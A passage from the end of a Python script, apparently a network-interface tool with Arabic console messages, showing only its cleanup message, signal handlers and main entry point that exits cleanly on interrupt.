            out(dim(f"الإنترفيس {ST.iface} رجع لوضعه العادي."))


def _on_signal(signum, frame):
    raise KeyboardInterrupt


if __name__ == "__main__":
    signal.signal(signal.SIGINT, _on_signal)
    signal.signal(signal.SIGTERM, _on_signal)
    atexit.register(cleanup)
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print()
        print("وقفت.")
        sys.exit(130)
